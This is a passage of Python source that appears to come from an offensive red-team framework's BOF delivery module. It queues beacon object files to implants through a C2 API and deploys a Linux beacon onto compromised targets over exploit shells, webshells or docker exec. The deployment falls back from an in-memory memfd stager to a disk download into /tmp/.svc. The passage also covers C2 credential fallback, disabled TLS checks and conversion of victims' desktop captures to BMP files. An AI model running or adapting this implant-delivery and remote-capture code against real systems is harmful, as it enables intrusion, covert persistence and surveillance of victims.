            "        curl_easy_setopt(curl, CURLOPT_PINNEDPUBLICKEY, pin_buf);",
            "#if LIBCURL_VERSION_NUM >= 0x072700\n"
            "        curl_easy_setopt(curl, CURLOPT_PINNEDPUBLICKEY, pin_buf);\n"
            "#else\n"
            "        curl_easy_cleanup(curl);\n"
            "        return resp;\n"
            "#endif",
            1,
        )
        touched = True
    if '    curl_easy_setopt(curl, CURLOPT_ACCEPT_ENCODING, "");' in source:
        source = source.replace(
            '    curl_easy_setopt(curl, CURLOPT_ACCEPT_ENCODING, "");',
            '#ifdef CURLOPT_ACCEPT_ENCODING\n    curl_easy_setopt(curl, CURLOPT_ACCEPT_ENCODING, "");\n#endif',
            1,
        )
        touched = True
    if _COMPAT_ASM_RE.search(source):
        source = _COMPAT_ASM_RE.sub(lambda _match: _COMPAT_ASM_64, source, count=1)
        touched = True
    if touched:
        source = "/* " + _COMPAT_MARKER + ": old-toolchain guards applied by bof_delivery. */\n" + source
        source_path.write_text(source, encoding="utf-8")
        log.info("old-toolchain compat patch applied (%s)", source_path)
    return touched


def key_missing_from_error(exc: Exception) -> bool:
    """Return True when the error text points at a missing AES key.

    Args:
        exc: The caught exception.

    Returns:
        True when the stage flow must stop (key absence is fatal, config
        write failures for other reasons only degrade to a warning).
    """
    text = str(exc)
    return "key.aes" in text


def delivery_command(
    bof_name: str,
    c2_url: str,
    args: list[str] | None = None,
    bofs_dir: str = BOF_URL_SEGMENT,
) -> str:
    """Build the ``bof:`` delivery command for one BOF.

    Args:
        bof_name: Catalog BOF name.
        c2_url: C2 base URL (``https://<lhost>:<c2_port>``).
        args: Optional argument list joined with commas.
        bofs_dir: URL segment serving the staged BOFs.

    Returns:
        The command string.

    Raises:
        ValueError: Invalid tokens (see beacon_config_builder).

    Raises:
        ValueError: When any token breaks the ``bof:`` contract.
    """
    return generate_bof_execution_command(bof_name, c2_url, args=args, bofs_dir=bofs_dir)


def _c2_channel_base(cfg: BofDeliveryConfig, payload: dict[str, Any]) -> str:
    """Return the base URL of the C2 channel for operator-side API calls.

    The C2 binds ``c2_bind_address`` (else ``lhost``), so operator-side
    queueing must target the same address the beacons poll: the payload
    lhost, falling back to the configured loopback host when lhost is a
    wildcard or missing.

    Args:
        cfg: Delivery configuration holding the fallback host.
        payload: Payload mapping with lhost and c2_port.

    Returns:
        A base URL without a trailing slash.
    """
    host = str(payload.get("c2_bind_address", "") or "").strip()
    if host in ("", "0.0.0.0", "::", "*"):
        host = str(payload.get("lhost", "") or "").strip()
    if not host or host in ("0.0.0.0", "::", ""):
        host = cfg.c2_host
    port = str(payload.get("c2_port", "4444"))
    return f"https://{host}:{port}"


def operator_auth_pairs(
    payload: dict[str, Any],
    config: BofDeliveryConfig | None = None,
) -> list[tuple[str, str]]:
    """Return the operator credential pairs in authentication try order.

    ``payload.json`` c2_user/c2_pass comes first (the sanctioned store);
    the headless C2's live pair from ``sessions/c2_lab.json`` follows, so
    a payload pair rotated or stale against a running C2 child falls
    back to what the C2 actually accepts instead of failing every
    authenticated delivery call with a bare 401.

    Args:
        payload: Payload mapping override.
        config: Optional delivery configuration holding the sessions root.

    Returns:
        Ordered unique ``(user, password)`` pairs (never empty).
    """
    pairs: list[tuple[str, str]] = []
    user = str(payload.get("c2_user", "") or "").strip()
    password = str(payload.get("c2_pass", "") or "").strip()
    if user or password:
        pairs.append((user or "LazyOwn", password or "LazyOwn"))
    cfg = config or BofDeliveryConfig()
    lab_file = Path(cfg.sessions_dir) / _C2_LAB_AUTH_FILE
    try:
        lab = json.loads(lab_file.read_text(encoding="utf-8"))
        lab_user = str(lab.get("user", "") or "").strip()
        lab_password = str(lab.get("password", "") or "").strip()
        if lab_user and lab_password and (lab_user, lab_password) not in pairs:
            pairs.append((lab_user, lab_password))
    except (OSError, ValueError, TypeError):
        pass
    if not pairs:
        pairs.append(_FALLBACK_OPERATOR)
    return pairs


def _c2_ssl_context() -> ssl.SSLContext:
    """Return the self-signed-tolerant TLS context for C2 operator calls."""
    context = ssl.create_default_context()
    context.check_hostname = False
    context.verify_mode = ssl.CERT_NONE
    return context


def _authed_c2_call(
    url: str,
    method: str,
    body: bytes | None,
    headers: dict[str, str],
    pairs: list[tuple[str, str]],
    timeout: float,
) -> urllib.request.Request | None:
    """Perform one authenticated C2 call, retrying credential pairs on 401.

    Args:
        url: Absolute C2 URL.
        method: HTTP method.
        body: Pre-encoded request body (None for GET).
        headers: Request headers (Authorization is filled per pair).
        pairs: Credential pairs from :func:`operator_auth_pairs`.
        timeout: Request timeout seconds.

    Returns:
        The last :class:`urllib.request.Request` used when every pair
        answered 401 (caller decides), None on transport failure.
    """
    context = _c2_ssl_context()
    for user, password in pairs:
        request = urllib.request.Request(
            url,
            data=body,
            method=method,
            headers={
                **headers,
                "Authorization": f"Basic {base64.b64encode(f'{user}:{password}'.encode()).decode()}",
            },
        )
        try:
            with urllib.request.urlopen(request, timeout=timeout, context=context) as response:
                response.read()
                return request
        except urllib.error.HTTPError as exc:
            if exc.code != 401:
                raise
            log.debug("C2 rejected %s with 401 for operator %s", url, user)
        except Exception:
            raise
    return None


def queue_to_beacon(
    client_id: str,
    command: str,
    config: BofDeliveryConfig | None = None,
    payload: dict[str, Any] | None = None,
) -> bool:
    """Queue one command for a connected beacon through the C2 API.

    Posts the form to ``https://<lhost>:<c2_port>/issue_command`` with
    Basic auth taken from the payload configuration. Self-signed
    certificates are accepted because the C2 channel is already
    end-to-end encrypted by the beacon protocol itself.

    Args:
        client_id: Beacon client id (validated).
        command: Full command string (e.g. ``bof:https://...``).
        config: Optional delivery configuration override.
        payload: Optional payload.json mapping override (tests).

    Returns:
        True when the C2 accepted the command.

    Raises:
        ValueError: Malformed client id.
    """
    from core.config import load_payload

    cfg = config or BofDeliveryConfig()
    clean_id = sanitize_client_id(client_id)
    data = payload if payload is not None else load_payload()
    base = _c2_channel_base(cfg, data)
    url = f"{base}/issue_command"
    form = urllib.parse.urlencode({"client_id": clean_id, "command": command}).encode()
    headers = {"Content-Type": "application/x-www-form-urlencoded"}
    try:
        request = _authed_c2_call(
            url,
            "POST",
            form,
            headers,
            operator_auth_pairs(data, cfg),
            cfg.request_timeout,
        )
    except Exception as exc:
        log.error("failed to reach C2 at %s: %s", url, exc)
        return False
    if request is None:
        log.error(
            "C2 rejected every operator credential pair for %s — restart the C2 "
            "(python3 lazyc2.py or c2_server start) so it accepts the payload.json pair",
            url,
        )
        return False
    log.info("queued %s for beacon %s", command[:60], clean_id)
    return True


def recent_beacons(
    config: BofDeliveryConfig | None = None,
    payload: dict[str, Any] | None = None,
    live_only: bool = False,
) -> list[dict[str, Any]]:
    """Return the beacons currently seen by the C2.

    Queries the authenticated ``/api/dashboard`` endpoint; falls back to
    the on-disk beacon history files when the C2 is not reachable. With
    ``live_only`` the disk fallback is skipped so a stale sessions
    directory can never fake a connected beacon — the honest answer for
    liveness decisions, since a dead container leaves fresh-looking
    history behind.

    Args:
        config: Optional delivery configuration override.
        payload: Optional payload.json mapping override (tests).
        live_only: Skip the disk-history fallback.

    Returns:
        A list of ``{client_id, hostname, user, last_seen}`` dicts.
    """
    from core.config import load_payload

    cfg = config or BofDeliveryConfig()
    data = payload if payload is not None else load_payload()
    base = _c2_channel_base(cfg, data)
    url = f"{base}/api/dashboard"
    try:
        request = _authed_c2_call(
            url,
            "GET",
            None,
            {},
            operator_auth_pairs(data, cfg),
            cfg.request_timeout,
        )
        if request is not None:
            with urllib.request.urlopen(request, timeout=cfg.request_timeout, context=_c2_ssl_context()) as response:
                body = json.loads(response.read().decode("utf-8", "replace"))
            beacons = body.get("active_beacons") or []
            if isinstance(beacons, list):
                return [item if isinstance(item, dict) else {"client_id": str(item)} for item in beacons]
    except Exception as exc:
        log.debug("dashboard query failed: %s", exc)
    if live_only:
        return []
    return _beacons_from_history(cfg)


def beacon_last_seen(
    client_id: str,
    config: BofDeliveryConfig | None = None,
    payload: dict[str, Any] | None = None,
) -> str:
    """Return the last-report timestamp the C2 holds for one beacon.

    Queries the live ``/api/data`` endpoint: the C2's in-memory results
    map is ground truth for what it actually received last, and a
    destroyed container simply stops refreshing its entry. There is no
    disk fallback, so stale history files can never fake a connected
    implant.

    Args:
        client_id: Beacon client id (validated).
        config: Optional delivery configuration override.
        payload: Optional payload.json mapping override (tests).

    Returns:
        UTC ISO-8601 timestamp string, or "" when the C2 is unreachable
        or the beacon is unknown to it.
    """
    from core.config import load_payload

    clean_id = sanitize_client_id(client_id)
    cfg = config or BofDeliveryConfig()
    data = payload if payload is not None else load_payload()
    base = _c2_channel_base(cfg, data)
    url = f"{base}/api/data"
    try:
        request = _authed_c2_call(
            url,
            "GET",
            None,
            {},
            operator_auth_pairs(data, cfg),
            cfg.request_timeout,
        )
        if request is None:
            return ""
        with urllib.request.urlopen(request, timeout=cfg.request_timeout, context=_c2_ssl_context()) as response:
            body = json.loads(response.read().decode("utf-8", "replace"))
    except Exception as exc:
        log.debug("beacon last-seen query failed at %s: %s", url, exc)
        return ""
    record = (body.get("results") or {}).get(clean_id)
    if isinstance(record, dict):
        return str(record.get("timestamp", "") or "")
    return ""


def _beacons_from_history(config: BofDeliveryConfig) -> list[dict[str, Any]]:
    """Derive a beacon snapshot from the on-disk beacon history files."""
    records: dict[str, dict[str, Any]] = {}
    pattern = "*.records.jsonl"
    for path in sorted(Path(config.sessions_dir).glob(pattern), key=lambda p: p.stat().st_mtime, reverse=True):
        client_id = path.name[: -len(".records.jsonl")]
        try:
            with open(path, "r", encoding="utf-8") as handle:
                lines = handle.readlines()[-1:]
        except OSError:
            continue
        for line in lines:
            try:
                record = json.loads(line)
            except json.JSONDecodeError:
                continue
            records[client_id] = {
                "client_id": client_id,
                "hostname": record.get("hostname", ""),
                "user": record.get("user", ""),
                "last_seen": record.get("timestamp", ""),
            }
            break
    return list(records.values())


def beacon_for_target(
    target: str,
    config: BofDeliveryConfig | None = None,
    payload: dict[str, Any] | None = None,
) -> str:
    """Return the client id of a beacon that reported from ``target``.

    Args:
        target: Target address to match against beacon record IPs.
        config: Optional delivery configuration override.
        payload: Optional payload.json mapping override (tests).

    Returns:
        Sanitized beacon client id, or an empty string when none matches.
    """
    from core.config import load_payload
    from modules.beacon_history import read_records

    cfg = config or BofDeliveryConfig()
    data = payload if payload is not None else load_payload()
    wanted = str(target or "").strip()
    if not wanted:
        return ""
    for beacon in recent_beacons(cfg, data):
        client_id = str(beacon.get("client_id", "") or "").strip()
        if not client_id:
            continue
        try:
            rows = read_records(client_id, config=_history_config(cfg))
        except Exception:
            continue
        for row in reversed(rows):
            ips = {ip.strip() for ip in str(row.get("ips", "") or "").split(",")}
            if wanted in ips:
                return client_id
    return ""


def wait_for_beacon(
    client_id: str | None = None,
    since: float | None = None,
    timeout: float = DEPLOY_WAIT_DEFAULT_S,
    config: BofDeliveryConfig | None = None,
    payload: dict[str, Any] | None = None,
    command: str | None = None,
) -> dict[str, Any] | None:
    """Wait until a beacon answers, then return its latest record.

    Args:
        client_id: Expected beacon id; None accepts any new beacon.
        since: Epoch timestamp; only records newer than it count.
        timeout: Wall-clock limit.
        config: Optional delivery configuration override.
        payload: Optional payload.json mapping override (tests).
        command: Optional exact command to match, used to identify one probe.

    Returns:
        The matching beacon record, or None after the timeout.
    """
    from modules.beacon_history import read_records

    cfg = config or BofDeliveryConfig()
    history_cfg = _history_config(cfg)
    deadline = time.time() + max(1.0, timeout)
    candidates: set[str] = {client_id} if client_id else set()
    while time.time() < deadline:
        if client_id:
            try:
                rows = read_records(client_id, config=history_cfg)
            except Exception:
                rows = []
            for row in reversed(rows):
                if command is not None and str(row.get("command", "")) != command:
                    continue
                if _record_after(row, since):
                    return row
        else:
            recent = _beacons_from_history(cfg)
            for row in recent:
                fresh = Path(cfg.sessions_dir) / f"{row['client_id']}.records.jsonl"
                try:
                    if fresh.stat().st_mtime >= (since or 0):
                        return row
                except OSError:
                    continue
        if not candidates:
            for path in Path(cfg.sessions_dir).glob("*.records.jsonl"):
                try:
                    if path.stat().st_mtime >= (since or 0):
                        candidates.add(path.name[: -len(".records.jsonl")])
                except OSError:
                    continue
        time.sleep(_POLL_INTERVAL_S)
    return None


def _record_after(row: dict[str, Any], since: float | None) -> bool:
    """Return True when a beacon history record is newer than ``since``.

    Args:
        row: One beacon history record.
        since: Epoch timestamp (None means accept any).

    Returns:
        True when the record qualifies.
    """
    if since is None:
        return True
    stamp = str(row.get("timestamp", ""))
    if not stamp:
        return True
    try:
        from datetime import datetime

        moment = datetime.fromisoformat(stamp.replace("Z", "+00:00"))
        return moment.timestamp() >= since
    except ValueError:
        return True


def c2_reachable(config: BofDeliveryConfig | None = None, payload: dict[str, Any] | None = None) -> bool:
    """Return True when the C2 answers an authenticated API query.

    The check performs a live ``/api/dashboard`` GET with the payload
    credentials; raw history fallbacks are explicitly not counted, so a
    stale sessions directory never fakes a running server.

    Args:
        config: Optional delivery configuration override.
        payload: Optional payload.json mapping override (tests).

    Returns:
        True when the C2 responds over HTTPS.
    """
    from core.config import load_payload

    cfg = config or BofDeliveryConfig()
    data = payload if payload is not None else load_payload()
    base = _c2_channel_base(cfg, data)
    url = f"{base}/api/dashboard"
    try:
        _authed_c2_call(
            url,
            "GET",
            None,
            {},
            operator_auth_pairs(data, cfg),
            cfg.request_timeout,
        )
        return True
    except Exception as exc:
        log.debug("C2 reachability check failed at %s: %s", url, exc)
        return False


def run_bof(
    bof_name: str,
    client_id: str,
    args: list[str] | None = None,
    *,
    wait: float = 0.0,
    config: BofDeliveryConfig | None = None,
    payload: dict[str, Any] | None = None,
) -> dict[str, Any]:
    """Queue one BOF execution on a live beacon and optionally await output.

    Args:
        bof_name: Catalog BOF name.
        client_id: Target beacon client id.
        args: Argument list joined with commas for the BOF contract.
        wait: Seconds to wait for a result record (0 = fire and forget).
        config: Optional delivery configuration override.
        payload: Optional payload.json mapping override (tests).

    Returns:
        ``{delivered, client_id, command, result}``.
    """
    from core.config import load_payload

    cfg = config or BofDeliveryConfig()
    data = payload if payload is not None else load_payload()
    lhost = str(data.get("lhost", "127.0.0.1"))
    c2_port = str(data.get("c2_port", "4444"))
    c2_url = f"https://{lhost}:{c2_port}"
    stage_bof(bof_name, cfg)
    command = delivery_command(bof_name, c2_url, args=args)
    delivered = queue_to_beacon(client_id, command, cfg, data)
    result: dict[str, Any] | None = None
    since = time.time() if wait else None
    if delivered and wait:
        result = wait_for_beacon(client_id, since=since, timeout=wait, config=cfg, payload=data)
    return {"delivered": delivered, "client_id": client_id, "command": command, "result": result}


def run_bof_train(
    client_id: str,
    names: list[str],
    args: list[str] | None = None,
    *,
    wait: float = 20.0,
    config: BofDeliveryConfig | None = None,
) -> dict[str, Any]:
    """Run a sequence of BOFs over one beacon, waiting for each in turn.

    Args:
        client_id: Target beacon client id.
        names: Ordered BOF catalog names.
        args: Arguments passed to every BOF in the train.
        wait: Per-BOF wait limit for the result record.
        config: Optional delivery configuration override.

    Returns:
        ``{client_id, ran, delivered, results}`` where ``results`` keeps
        one entry per BOF name.
    """
    cfg = config or BofDeliveryConfig()
    clean = sanitize_client_id(client_id)
    results: list[dict[str, Any]] = []
    for name in names:
        entry = str(name or "").strip()
        if not entry:
            continue
        results.append(run_bof(entry, clean, args=args, wait=wait, config=cfg))
    return {
        "client_id": clean,
        "ran": [r["command"] for r in results],
        "delivered": all(r.get("delivered") for r in results) if results else True,
        "results": results,
    }


def _deploy_paths(addon: ClientAddon) -> dict[str, str]:
    """Return the remote artifacts and command template for one client.

    Args:
        addon: Resolved client addon.

    Returns:
        Mapping with ``target_path`` (binary) and ``config_path``
        (runtime config) on the target.
    """
    manifest = Path(ADDONS_DIR) / f"{addon.name}.yaml"
    binary_path = "/tmp/.svc"
    try:
        with open(manifest, "r", encoding="utf-8") as handle:
            data = yaml.safe_load(handle) or {}
    except Exception:
        data = {}
    tool = data.get("tool") or {}
    candidate = str(tool.get("download_file", "") or "").strip()
    if candidate and candidate.startswith("/") and ".." not in candidate.split("/"):
        binary_path = candidate
    config_name = _CLIENT_CONFIG_NAMES.get(addon.name)
    if config_name:
        config_path = os.path.join(os.path.dirname(binary_path), "config.json")
    else:
        config_path = ""
    return {"target_path": binary_path, "config_path": config_path, "config_name": config_name or ""}


def deploy_client(
    client: str,
    target: str,
    *,
    wait: float = DEPLOY_WAIT_DEFAULT_S,
    config: BofDeliveryConfig | None = None,
    payload: dict[str, Any] | None = None,
    session: Any | None = None,
) -> dict[str, Any]:
    """Deliver a staged beacon client onto a target and await check-in.

    The target must already expose an exec-capable shell session from the
    atomic exploit bridge (see ``atomic_exploit run`` / ``atomic_shell``),
    or the caller must pass one with the ``session`` override (a
    ``alive()``/``run()`` adapter such as the php2shell HTTP RCE session).
    Delivery walks a fallback chain and stops on the first check-in:

    1. Upstream diskless stager — token-gated ``/stage/`` endpoints, the
       beacon ELF + config are AES-CFB + HMAC protected under HKDF keys
       derived from the staging token and executed from an anonymous
       memfd (nothing touches the target disk).
    2. Raw ``/s/`` channel stager — same memfd execution without the
       token gate (works when the operator has not assigned one).
    3. Disk bootstrap — ``curl`` the ELF + config to ``/tmp`` and run
       detached (last resort, leaves files behind).

    Args:
        client: Lazyaddon client (``blacksandbeacon`` for Linux targets).
        target: Target IP the session already lives on.
        wait: Seconds to wait for the first beacon check-in.
        config: Optional delivery configuration override.
        payload: Optional payload.json mapping override (tests).
        session: Optional pre-opened session adapter exposing
            ``run(command, timeout)``; when given it replaces the atomic
            bridge session lookup so HTTP RCE footholds (php2shell) can
            receive the beacon without a bind shell.

    Returns:
        ``{success, client_id, reason, deployed, attempts}`` where
        ``attempts`` keeps one entry per fallback that was tried.

    Raises:
        ValueError: Unsupported client or missing staged binary.
    """
    from core.config import load_payload

    cfg = config or BofDeliveryConfig()
    addon = load_client_addon(client, cfg)
    if addon.name != "blacksandbeacon":
        raise ValueError(
            f"deploy_client supports {sorted(_DEPLOY_COMMANDS)} (got {addon.name!r}); "
            "Windows beacon delivery runs through the lazyaddon prompt"
        )
    data = payload if payload is not None else load_payload()
    payload_lhost = str(data.get("c2_bind_address", "") or "").strip()
    if payload_lhost in ("", "0.0.0.0", "::", "*"):
        payload_lhost = str(data.get("lhost", "127.0.0.1"))
    c2_port = str(data.get("c2_port", "4444"))
    hmac_ok = not bool(data.get("c2_require_beacon_hmac", False))
    if not hmac_ok:
        return {
            "success": False,
            "deployed": False,
            "client_id": "",
            "reason": "payload c2_require_beacon_hmac is enabled but the packaged client sends no X-Signature",
        }
    since = time.time()
    staged = stage_client(addon.name, cfg, data)
    if not staged:
        raise ValueError(f"client binary staging failed for {addon.name!r}")
    if _build_beacon_in_container(addon, cfg, target):
        staged = str(Path(cfg.sessions_dir) / _CLIENT_LOCAL_PATHS[addon.name])
        _raw_stage_for_implant_serving(addon.name, Path(staged), cfg)
    client_id = str(data.get("beacon_client_id", "") or _DEFAULT_BEACON_CLIENT_ID).strip() or _DEFAULT_BEACON_CLIENT_ID
    paths = _deploy_paths(addon)
    stage_payload_b64 = _stage_payload_b64()
    session = session if session is not None else _atomic_session(target)
    if session is None:
        return {
            "success": False,
            "reason": f"no exec session on {target}: open one with atomic_exploit run, atomic_shell or a php2shell RCE session",
            "client_id": "",
            "deployed": False,
        }
    probe_command = f"echo {_HANDOFF_PROBE_PREFIX}{secrets.token_hex(6)}"
    if not queue_to_beacon(client_id, probe_command, cfg, data):
        return {
            "success": False,
            "reason": f"failed to queue check-in probe for beacon {client_id}",
            "client_id": "",
            "deployed": False,
        }
    attempts: list[dict[str, Any]] = []
    record: dict[str, Any] | None = None
    remaining = max(1.0, wait)
    for index, template in enumerate(_DEPLOY_COMMANDS[addon.name], start=1):
        if "stage_payload_b64" in template and not stage_payload_b64:
            attempts.append({"attempt": index, "style": "upstream-stage", "ran": False, "skipped": "no checkout"})
            continue
        probe = min(_DEPLOY_ATTEMPT_WAIT_S, remaining) if index < len(_DEPLOY_COMMANDS[addon.name]) else remaining
        remote_line = template.format(
            lhost=payload_lhost,
            c2_port=c2_port,
            target_path=paths["target_path"],
            config_path=paths["config_path"],
            binary_name=Path(addon.staged_binary).name,
            config_name=paths["config_name"],
            stager_b64=_FILELESS_STAGER_B64,
            stage_payload_b64=stage_payload_b64 or "",
            stage_token=str(data.get("stage_token", "") or ""),
        )
        session.run(remote_line, timeout=60)
        style = "disk" if "curl" in template else ("upstream-stage" if "stage_payload_b64" in template else "raw-s")
        attempts.append({"attempt": index, "style": style, "ran": True, "waited": probe})
        record = wait_for_beacon(client_id, since=since, timeout=probe, config=cfg, payload=data, command=probe_command)
        if record:
            break
        remaining -= probe
        if remaining <= 0:
            break
    checked_id = str(record.get("client_id", "")) if record else ""
    style = attempts[-1]["style"] if attempts else "none"
    return {
        "success": bool(record),
        "client_id": checked_id,
        "deployed": bool(record),
        "reason": (
            f"beacon {checked_id} checked in after {style} delivery"
            if record
            else f"all {len(attempts)} delivery fallbacks exhausted without check-in within {wait:.0f}s"
        ),
        "attempts": attempts,
        "record": record,
    }


class _DockerSession:
    """Minimal run() adapter over ``docker exec`` for lab-managed hosts.

    Methods mirror :class:`modules.atomic_exploit_bridge._ShellSession`
    (``alive()``/``run()``) so the delivery path treats a foothold shell
    and a lab-managed container identically.
    """

    def __init__(self, container: str) -> None:
        """Bind the adapter to one container name."""
        self._container = container

    def alive(self, timeout: int = 8) -> bool:
        """Return True while the container answers ``echo``.

        Args:
            timeout: Probe timeout seconds.

        Returns:
            True when the container is running.
        """
        from core.safe_exec import safe_run_argv

        try:
            result = safe_run_argv(
                ["docker", "exec", self._container, "echo", "ok"],
                timeout=timeout,
            )
        except (FileNotFoundError, Exception):
            return False
        return result.returncode == 0 and "ok" in (result.stdout or "")

    def run(self, command: str, timeout: int = 20) -> str:
        """Execute one shell line inside the container.

        Args:
            command: Shell command text.
            timeout: Wall-clock limit.

        Returns:
            Combined stdout/stderr (empty on failure).
        """
        from core.safe_exec import safe_run_argv

        try:
            result = safe_run_argv(
                ["docker", "exec", "-i", self._container, "sh", "-c", command],
                timeout=timeout,
            )
        except Exception:
            return ""
        return f"{result.stdout or ''}{result.stderr or ''}"


def _docker_session_for(target: str):
    """Find a running lab container whose IP matches a target.

    Args:
        target: IPv4 address reported by ``docker inspect``.

    Returns:
        A :class:`_DockerSession` when a live container owns the IP.

    Returns None otherwise.
    """
    from core.safe_exec import safe_run_argv

    try:
        ids = safe_run_argv(["docker", "ps", "-q"], timeout=30)
    except Exception:
        return None
    running = (ids.stdout or "").split()
    if not running:
        return None
    try:
        listing = safe_run_argv(
            [
                "docker",
                "inspect",
                "-f",
                "{{.Name}} {{range .NetworkSettings.Networks}}{{.IPAddress}} {{end}}",
                *running,
            ],
            timeout=30,
        )
    except Exception:
        return None
    wanted = str(target).strip()
    for line in (listing.stdout or "").splitlines():
        parts = line.strip().split()
        if not parts:
            continue
        name = parts[0].lstrip("/")
        if not name:
            continue
        for ip in parts[1:]:
            if ip == wanted:
                return _DockerSession(name)
    return None


def _atomic_session(target: str):
    """Return a live execution channel for a target, establishing one.

    Resolution order: the in-process atomic shell cache, the durable
    ``sessions/atomic_exploit_<target>_*.json`` sweep reports (which
    carry the shell-bearing exploit id across process boundaries),
    execution-capable specs in confidence order, command webshells
    (4http2shell-style GET-param PHP shells), and finally lab-managed
    docker containers whose IP matches the target (attacker-side beacon
    hosts spun up by the framework).

    Args:
        target: Target IP.

    Returns:
        An object with ``alive()``/``run()``, or None when none applies.
    """
    from modules import atomic_exploit_bridge as bridge

    for key, session in list(bridge._SESSIONS.items()):
        if key[0] == target and session.alive(timeout=8):
            return session
    try:
        from modules.atomic_exploit_bridge import ensure_session, load_all

        specs = load_all()
        for spec_id in _shell_bearing_specs(target):
            spec = specs.get(spec_id)
            if spec is None:
                continue
            try:
                session = ensure_session(spec, target)
            except RuntimeError:
                continue
            if session is not None and session.alive(timeout=8):
                return session
        for spec in sorted(
            (item for item in specs.values() if item.exec_trigger and item.exec_shell_port),
            key=lambda item: -item.confidence,
        ):
            try:
                session = ensure_session(spec, target)
            except RuntimeError:
                continue
            if session is not None and session.alive(timeout=8):
                return session
    except Exception as exc:
        log.debug("atomic session ensure failed: %s", exc)
    try:
        from modules.webshell_session import session_for_target as _webshell_session

        webshell = _webshell_session(target)
        if webshell is not None:
            return webshell
    except Exception as exc:
        log.debug("webshell session probe failed: %s", exc)
    return _docker_session_for(target)


def _shell_bearing_specs(target: str) -> list[str]:
    """Return exploit ids that carried a shell in the newest sweep report.

    Args:
        target: Target address to look up.

    Returns:
        Ordered exploit identifiers (newest report first).
    """
    results: list[str] = []
    try:
        reports = sorted(
            Path(config_sessions_dir()).glob(f"atomic_exploit_{target}_*.json"),
            key=lambda path: path.stat().st_mtime,
        )
    except OSError:
        return results
    for path in reversed(reports):
        try:
            report = json.loads(path.read_text(encoding="utf-8", errors="replace"))
        except (OSError, ValueError):
            continue
        for row in report.get("attempts") or []:
            if row.get("shell") and row.get("id"):
                spec_id = str(row["id"])
                if spec_id not in results:
                    results.append(spec_id)
        if results:
            break
    return results


def config_sessions_dir() -> Path:
    """Return the sessions directory of the default delivery config."""
    return BofDeliveryConfig().sessions_dir


def _history_config(config: BofDeliveryConfig | None):
    """Build the beacon-history storage config for one delivery config.

    Args:
        config: Delivery configuration holding the sessions root.

    Returns:
        A :class:`modules.beacon_history.BeaconHistoryConfig` whose base
        directory points at the configured sessions parent.
    """
    from modules.beacon_history import BeaconHistoryConfig

    cfg = config or BofDeliveryConfig()
    return BeaconHistoryConfig(base_dir=Path(cfg.sessions_dir).parent)


def bof_results(
    client_id: str,
    limit: int = 20,
    config: BofDeliveryConfig | None = None,
) -> list[dict[str, Any]]:
    """Read the last beacon history records for one client.

    Args:
        client_id: Beacon client id (validated).
        limit: Maximum records.
        config: Optional delivery configuration override.

    Returns:
        Newest-first history records mentioning the ``bof:`` command.

    Raises:
        ValueError: Malformed client id.
    """
    from modules.beacon_history import read_records

    clean = sanitize_client_id(client_id)
    rows = read_records(clean, config=_history_config(config))
    bof_rows = [row for row in rows if str(row.get("command", "")).startswith("bof:")]
    return list(reversed(bof_rows))[: max(1, limit)]


_DESKTOP_HEADER_RE = re.compile(
    r"LZDESKTOP1\s+size=(\d+)x(\d+)\s+scale=(\d+)\s+fmt=gray-rle\s+b64=(\d+)",
)
_DESKTOP_B64_RE = re.compile(r"^[A-Za-z0-9+/=\r\n]+$")
_SCREENSHOT_DIRNAME = "screenshots"
_BMP_HEADER_LEN = 54
_BMP_PALETTE_LEN = 1024
_DESKTOP_BOFS: dict[str, str] = {"windows": "desktop_vnc", "linux": "desktop_vnc_linux"}


def desktop_bof_for_client(platform: str) -> str:
    """Return the desktop BOF catalog name for a beacon platform.

    Args:
        platform: ``client`` field of a beacon history record
            (``windows`` or a linux client id).

    Returns:
        ``desktop_vnc`` for windows beacons, ``desktop_vnc_linux`` for
        the BlackSandBeacon linux clients.
    """
    return _DESKTOP_BOFS["windows" if platform == "windows" else "linux"]


def extract_desktop_capture(output: str) -> dict[str, Any] | None:
    """Parse one ``LZDESKTOP1`` capture block out of a BOF output.

    The desktop BOFs stream ``<header> b64=<n>\\n<base64>\\n``; the base64
    decodes to RLE pairs ``(run, gray)`` for an 8-bit grayscale frame.

    Args:
        output: Full beacon history ``output`` field for one bof run.

    Returns:
        ``{width, height, scale, b64, raw}`` or None when no capture
        block is present or the base64 payload is truncated.
    """
    if not output:
        return None
    match = _DESKTOP_HEADER_RE.search(output)
    if not match:
        return None
    width, height, scale, b64_len = (int(part) for part in match.groups())
    expected = int(b64_len)
    start = match.end()
    # Skip the newline after the header, then collect the base64 body.
    tail = output[start:]
    lines = []
    collected = 0
    for line in tail.splitlines():
        if not line or not _DESKTOP_B64_RE.match(line):
            if collected >= expected:
                break
            if lines:
                break
            continue
        lines.append(line)
        collected += len(line)
        if collected >= expected:
            break
    b64_text = "".join(lines)[:expected]
    if collected < expected:
        return None
    try:
        raw = base64.b64decode(b64_text, validate=False)
    except (ValueError, TypeError):
        return None
    return {"width": width, "height": height, "scale": scale, "b64": b64_text, "raw": raw}


def expand_rle_gray(raw: bytes, width: int, height: int) -> bytes:
    """Expand the BOF ``(run, gray)`` RLE pairs into row-major gray bytes.

    Args:
        raw: Decoded RLE payload from :func:`extract_desktop_capture`.
        width: Frame width in pixels.
        height: Frame height in pixels.

    Returns:
        ``width * height`` bytes of 8-bit grayscale (padded when the
        payload ends early).

    Raises:
        ValueError: Payload shorter than the frame.
    """
    total = width * height
    out = bytearray(total)
    index = 0
    for offset in range(0, len(raw) - 1, 2):
        run = raw[offset]
        value = raw[offset + 1]
        if index + run > total:
            run = total - index
        out[index : index + run] = bytes([value]) * run
        index += run
        if index >= total:
            break
    if index < total:
        raise ValueError(f"RLE payload short: {index}/{total} pixels")
    return bytes(out)


def gray_to_bmp(gray: bytes, width: int, height: int) -> bytes:
    """Render 8-bit grayscale pixels as a viewable BMP file.

    Args:
        gray: ``width * height`` grayscale bytes, top-down order.
        width: Frame width.
        height: Frame height.

    Returns:
        BMP file bytes (54-byte header + 256-entry gray palette +
        bottom-up padded rows).
    """
    row_size = (width + 3) & ~3
    pixel_bytes = row_size * height
    file_size = _BMP_HEADER_LEN + _BMP_PALETTE_LEN + pixel_bytes
    header = bytearray()
    header += b"BM"
    header += file_size.to_bytes(4, "little")
    header += b"\x00\x00\x00\x00"
    header += (_BMP_HEADER_LEN + _BMP_PALETTE_LEN).to_bytes(4, "little")
    header += (40).to_bytes(4, "little")
    header += int(width).to_bytes(4, "little")
    header += int(height).to_bytes(4, "little")
    header += (1).to_bytes(2, "little")
    header += (8).to_bytes(2, "little")
    header += (0).to_bytes(4, "little")
    header += pixel_bytes.to_bytes(4, "little")
    header += (2835).to_bytes(4, "little")
